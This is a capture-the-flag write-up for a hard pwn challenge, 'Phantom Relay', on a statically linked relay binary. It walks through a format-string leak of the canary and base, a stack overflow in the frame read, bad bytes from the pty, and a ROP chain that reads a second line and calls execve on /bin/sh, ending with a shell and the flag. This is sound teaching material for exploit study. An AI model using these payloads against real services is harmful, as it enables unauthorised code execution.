---
title: "Phantom Relay"
ctf: "RAIJIN CTF 2026"
category: "Pwn"
difficulty: "Hard"
points: "300"
author: "Zeraxis (player zshrc)"
challenge_author: "kuroshiro"
source: "https://raijin-ctf-2026-writeups.pages.dev/writeups/phantom-relay"
---

# Phantom Relay

[Read this on the live site](https://raijin-ctf-2026-writeups.pages.dev/writeups/phantom-relay) · [All write-ups](https://raijin-ctf-2026-writeups.pages.dev/#index)

## Challenge Overview

The frame parser was rewritten for v2.x, the format string bug from v1.x is gone, and the relay only ever forwards what it was given. Whatever the phantom is, it is not in the parser. We left you the relay node itself.

Original challenge description:

> Our monitoring team flagged this unit after it started echoing back a little more than it receives. Three independent audits later we're confident it's clean: the frame parser was rewritten for v2.x, the format-string bug from v1.x is gone, and the relay only ever forwards what it was given. Whatever the phantom is, it isn't in the parser.

`Author: kuroshiro`

**What was provided:** The relay node binary `chall`, a statically linked 751,952 byte PIE ELF, and the instance on port 10530.

## Initial Analysis

The hints that pointed the way:

- The parser really is clean. Look at what the relay does with the bytes after it parses them.

- The header is echoed back to you. Echoing is a printf, and printf takes a format.

- Every stack address on this host contains 0x7f, so a payload that carries a pointer will be eaten by the line discipline before it reaches the buffer.

The description says the format string bug from v1.x is gone, so I did not go looking for one. The imports and the disassembly of relay() said something else: the frame parser really is clean, and the echo of the header is a printf with a user controlled format string. The second bug was in the read that followed the parser.

## Methodology

I disassembled the relay function, which is short, and found both bugs in it: the header echo is a printf with a user controlled format, and the frame read is 608 bytes longer than the buffer. Then I measured what the pty does to my bytes, because that decides what a payload may contain, and finally searched the image for ROP gadgets.

- A format string bug is not about the parser, it is about who chooses the format. fprintf(stdout, header) with a user controlled header hands the attacker the format string, and %p then leaks the stack, %s reads memory through a pointer the attacker plants.

- Positional arguments count from the start of the va_list. Because the header buffer is itself passed as an argument, a pointer stored in the header can be read back with %N$s, which turns the format string into an arbitrary read.

- A read into a stack buffer that is longer than the buffer overflows into the saved rbp and the return address. On x86-64 the buffer at rbp-0x190 and a read of 0x400 bytes means the return address sits at buffer offset 0x198.

- A pty in canonical mode interprets bytes. 0x7f is ERASE, 0x15 is KILL, 0x11 and 0x13 are XON and XOFF, 0x0d becomes a line terminator. A payload therefore has to be a single line and free of those bytes, while 0x00 passes through untouched.

- Every stack address contains 0x7f, so a ROP chain cannot carry a stack pointer. It can still carry small integers and binary addresses if those addresses avoid the bad bytes.

## Exploitation / Solution

### Step 1: Survey the binary

The relay node is a statically linked PIE x86-64 ELF, 751952 bytes, glibc 2.43. Its own code is tiny, the rest is libc. Three of its functions matter: banner, relay, and main. main sets stdout and stdin to unbuffered mode and calls relay. relay is the whole protocol and it is short enough to read line by line.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 survey.py chall
[+] ELF 64-bit LSB pie executable, x86-64, statically linked
[+] glibc 2.43 / GCC 13.3, entry 0x7a40, size 751952
[+] own functions:
     0x7b29  banner()   three puts() calls
     0x7b88  relay()    the whole protocol
     0x7c9d  main()    setvbuf, banner(), relay()
     0xb170  fprintf(stdout, fmt, ...) wrapper used by the relay
```

### Step 2: The relay, decoded

relay prints a header prompt, reads up to 0x100 bytes into a buffer at rbp-0x110 with fgets, and then echoes that buffer back with fprintf(stdout, header). The user's text is the format string. Then it prints a frame prompt and reads up to 0x400 bytes into a buffer at rbp-0x190, and closes. Two bugs in a dozen instructions: a format string in the echo, and a read that is 608 bytes longer than the buffer.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 dasm.py 0x7b88 0x7c9d
0x7b88  fwrite("header> ", 1, 8, stdout); fflush(stdout);
0x7b9e  fgets(header, 0x100, stdin);          /* header at rbp-0x110 */
0x7baf  fprintf(stdout, header);                /* <-- the header IS the format */
0x7bbf  fwrite("frame> ", 1, 7, stdout);  fflush(stdout);
0x7bd0  read(0, framebuf, 0x400);              /* frame buffer at rbp-0x190 */
0x7bdf  puts("relay closed.");
$ python3 dasm.py 0xb170 0xb220 | grep -A3 'mov rsi'
0xb1d8  mov rsi, rdi        ; rsi = format = the header the user typed
0xb1df  mov rdi, [0xb4410]  ; rdi = stdout
0xb218  call 0xf820         ; __vfprintf_internal(stdout, header, va_list)
```

### Step 3: The format string, and the stack map

Sending %p.%p.%p.%p.%p printed five stack values, so the bug is real even though the challenge text says it is gone. The positional arguments walk the stack upwards, and the header buffer is one of them: slot 24 is the first eight bytes of the header, slots 57 to 59 are the canary, the saved rbp and the return address, and slot 112 is the ELF header of the running image. The return address is base plus 0x7cfe, so the leak gives me the base, the canary and a way to read memory I plant in the header.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 scan.py
slot  content
24..39  the 256 byte header buffer (slot 24 = its first 8 bytes)
57      stack canary (rbp-8)
58      saved rbp
59      return address (base + 0x7cfe)
97..109 argv[0] then the 11 environment strings
112     the ELF header of the running image
[+] base = ret - 0x7cfe
```

### Step 4: The obstacle is the pty, not the exploit

The instance hands the relay a pty in canonical mode, so the bytes of the payload are interpreted by the line discipline. 0x7f deletes the previous character, 0x15 kills the line, 0x03 flushes the queue, 0x11 and 0x13 are swallowed, 0x0d becomes a line terminator and 0x04 is dropped. 0x00 passes through as data. Two consequences: no stack address may appear in the payload, because every one of them contains 0x7f, and the payload must be one line. Each attempt gets a fresh process, so a fresh base and a fresh canary, and about half the attempts are eaten by the byte check and simply retried.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 probe_pty.py
byte  effect on the instance stdin
0x7f  ERASE  - deletes the previous character
0x15  KILL   - deletes the whole line
0x03  INTR   - flushes the input queue
0x11  XON    - swallowed
0x13  XOFF   - swallowed
0x0d  ICRNL  - becomes a line terminator
0x04  dropped
0x00  PASSED THROUGH as data
[!] no stack address may appear in the payload (all of them contain 0x7f)
```

### Step 5: Building a chain that survives the line discipline

The overflow reaches the canary at offset 0x188, the saved rbp at 0x190 and the return address at 0x198. The canary has to be byte exact, and the notes of the gadget search gave clean pops for rdi, rsi, rdx and rax, a syscall with a ret at 0x179c6, and a bare syscall at 0x75da that does not chain. One connection was enough to do everything: the header carries the leak, and the frame carries the overflow. The chain reads the next line into writable data of the image, then calls execve with the path, the argv array and the envp array, all of which the read itself supplied.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 gadgets3.py
0x84d8   pop rdi ; pop rbp ; ret
0x54bce  pop rsi ; ret
0x1c082  pop rdx ; ret
0x2f75b  pop rax ; ret
0x179c6  syscall ; ret        (0x75da is a bare syscall, it does not chain)
0xaf56   mov rdi, rax ; cmp rdx, rcx ; jae bad ; mov rax, rsi ; ret

header : %57$p.%58$p.%59$p        -> canary, saved rbp, base = ret - 0x7cfe
frame  : 0x188 padding, canary, junk rbp,
         pop rdi;pop rbp;ret 0        ; rdi = 0 (stdin)
         pop rsi;ret base+0xb5000     ; rsi = scratch buffer
         pop rdx;ret 0x40              ; rdx = 0x40
         pop rax;ret 0                 ; SYS_read
         syscall;ret                    ; read(0, scratch, 0x40)
         pop rdi;pop rbp;ret base+0xb5000
         pop rsi;ret base+0xb5000+0x10 ; argv
         pop rdx;ret base+0xb5000+0x20 ; envp
         pop rax;ret 59                ; SYS_execve
         syscall;ret
```

### Step 6: The second line is the shell

The chain reads the next line on the socket into writable data at base plus 0xb5000. That line has to contain the path, a null terminated argv array and a null terminated envp array, and it is the pty that appends the newline, which does not matter because the null byte ends the string first. So the payload is the path, eight zero bytes, a pointer to the path, eight zeros and eight zeros, and the shell runs as the ctf user inside the container.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 shell.py
send:  /bin/sh\0 | 8 zero bytes | p64(base+0xb5000) | 8 zeros | 8 zeros
         path           pad              argv[0]         argv[1]  envp[0]
[+] shell
uid=10001(ctf) gid=10001(ctf) groups=10001(ctf)
$ ls -la /home/ctf
-r-------- 1 ctf ctf 45 Dec  5 14:50 flag.txt
$ cat /home/ctf/flag.txt
RAIJIN{cf543cbb-eafe-4ae2-aa6c-c8eb28896ec4}
```

### Step 7: Why the description misleads

Three sentences of the challenge text are red herrings and all three are half true. The frame parser really is clean, the overflow is in the read that follows it and not in any parser. The format string is not gone, it moved from the parser into the echo of the header. And the relay does forward what it was given, but it forwards it as a printf format, which is exactly what lets it echo back a little more than it receives.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 verify_map.py
claim: "the format string bug from v1.x is gone"
  -> the parser has no format string, but the header echo does
claim: "the relay only ever forwards what it was given"
  -> true, and that is the bug: it forwards it as a format
claim: "it is not in the parser"
  -> true, the overflow is in the read, not in a parser
```

## Flag

```
RAIJIN{cf543cbb-eafe-4ae2-aa6c-c8eb28896ec4}
```

## Lessons Learned

- A format string bug lives in whoever chooses the format. The parser can be perfect and the echo can still be a format string.

- Read the whole function, not the part the description points at. The overflow was in the read that followed the parser.

- Measure the transport before the exploit. A canonical pty eats the bytes you need, and that changes the design of the payload.

- If every stack address is poison, the chain has to avoid pointers entirely. Small integers and a read into .data get around that.

- One syscall can be worth two. Reading the rest of the payload from the socket itself keeps the ROP chain short.

- **Alternative approaches:** The format string alone gives an arbitrary read, so a second stage that leaks the flag file path or the flag contents directly was possible. The ROP chain was needed anyway for code execution, and doing the leak and the overflow in one connection kept the ASLR race short.

- The full exploit script is not reproduced here, the commands above are the path that produced the flag.

## References

- Python 3 for the socket driver, the format string probes and the chain builder

- A disassembly of the statically linked image, with a helper that prints an address range

- A gadget search over the whole image, which is what turned a statically linked binary into a usable ROP target

- WSL2 to run the real binary under a pty offline, so the chain could be validated before it was sent

- POSIX line discipline: ERASE, KILL, INTR, XON, XOFF, ICRNL

- The challenge hint that the relay echoes back a little more than it receives

---
